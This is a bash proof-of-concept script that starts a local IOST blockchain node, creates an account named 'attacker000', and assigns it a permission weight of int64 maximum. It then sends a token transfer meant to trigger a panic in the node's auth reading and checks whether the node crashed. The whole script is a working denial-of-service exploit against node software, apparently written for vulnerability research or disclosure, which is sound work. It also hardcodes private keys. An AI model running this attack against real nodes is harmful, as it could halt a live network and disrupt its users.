#!/usr/bin/env bash
# zzau2: F20 from an ordinary user account (created via auth.iost signUp, not the genesis admin)
set -u
export LD_LIBRARY_PATH="$PWD/vm/v8vm/v8/libv8/_linux_amd64"
ADMIN_KEY="K1AqHEnk8Y4PEeY2UzyQJEUUgFhDK21tUGsoG49Mrqgx8n69iMWR91UdDYeAr6tWotNEtdSeNiiqguJwZNVP4sB"
PROD_KEY="1rANSfcRzr4HkhbUFZ7L1Zp69JZZHiDDq5v7dNSbbEqeU4jxy3fszV4HGiaLQEyqVpS1dKT9g7zCVRxBVzuiUzB"
IW=(./bin/iwallet -s 127.0.0.1:30002 --chain_id 1020 --account_dir /tmp/iwAU2 --expiration 90)
rm -rf /tmp/iwAU2; mkdir -p /tmp/iwAU2
PIDF=/tmp/nodeAU2.pid
sep() { echo; echo "===== $* ====="; }
pid() { cat "$PIDF" 2>/dev/null; }
head_blk() { curl -s -m 5 -X POST 127.0.0.1:30001/getChainInfo -d '{}' | python3 -c "import sys,json;print(json.load(sys.stdin).get('head_block'))" 2>/dev/null; }

cat > /tmp/au2.yml <<YML
acc:
  id: producer000
  seckey: "$PROD_KEY"
  algorithm: ed25519
genesis: config/genesis
vm:
  jspath: vm/v8vm/v8/libjs/
  loglevel: ""
db:
  ldbpath: storageAU2
p2p:
  listenaddr: 127.0.0.1:30000
  seednodes: []
  chainid: 1020
  version: 1
  datapath: p2pAU2
  inboundConn: 20
  outboundConn: 10
  adminPort: 30005
rpc:
  enable: true
  gatewayaddr: 127.0.0.1:30001
  grpcaddr: 127.0.0.1:30002
  trytx: false
  exectx: false
  allowOrigins:
    - "*"
debug:
  listenaddr: 127.0.0.1:30003
log:
  filelog:
    path: logsAU2
    level: info
    enable: true
  consolelog:
    level: info
    enable: true
YML
rm -rf storageAU2 p2pAU2 logsAU2; mkdir -p storageAU2 p2pAU2 logsAU2
(./bin/iserver -f /tmp/au2.yml > nodeAU2.log 2>&1 & echo $! > "$PIDF")
for _ in $(seq 1 60); do curl -s -m 2 -X POST 127.0.0.1:30001/getChainInfo -d '{}' | grep -q head_block && break; sleep 2; done
sleep 6
"${IW[@]}" account import admin "$ADMIN_KEY" 2>&1 | tail -1
"${IW[@]}" sys gas-pledge 200 --account admin 2>&1 | tail -1
"${IW[@]}" sys ram-buy 200000 --account admin 2>&1 | tail -1
sleep 3

sep "create ordinary user account attacker000"
timeout 120 "${IW[@]}" account create attacker000 --account admin --initial_balance 50 --initial_gas_pledge 60 --initial_ram 20000 2>&1 | tail -2
sleep 3
echo "alive=$(kill -0 "$(pid)" 2>/dev/null && echo yes || echo no) head=$(head_blk)"

sep "step1 (attacker000): assignPermission weight 9223372036854775807"
OUT=$("${IW[@]}" call auth.iost assignPermission '["attacker000","active","zzv1",9223372036854775807]' --account attacker000 --signers "attacker000@owner" --gas_limit 4000000 2>&1)
echo "$OUT" | tail -6
sleep 4
echo "alive=$(kill -0 "$(pid)" 2>/dev/null && echo yes || echo no) head=$(head_blk)"
curl -s -m 5 -X POST 127.0.0.1:30001/getContractStorage \
  -d '{"id":"auth.iost","key":"auth","field":"attacker000","byField":"attacker000","by_longest_chain":true}' | head -c 700; echo

sep "step2 (attacker000): token transfer -> ReadAuth panic"
OUT=$("${IW[@]}" call token.iost transfer '["iost","attacker000","admin","1",""]' --account attacker000 --gas_limit 4000000 2>&1); echo "$OUT" | tail -6
sleep 4
echo "alive=$(kill -0 "$(pid)" 2>/dev/null && echo yes || echo no) head=$(head_blk)"

sep "FINAL alive=$(kill -0 "$(pid)" 2>/dev/null && echo yes || echo no) head=$(head_blk)"
echo "--- node log tail ---"; tail -30 nodeAU2.log | cut -c1-300
kill "$(pid)" 2>/dev/null || true
echo "===== ZZAU2 DONE ====="
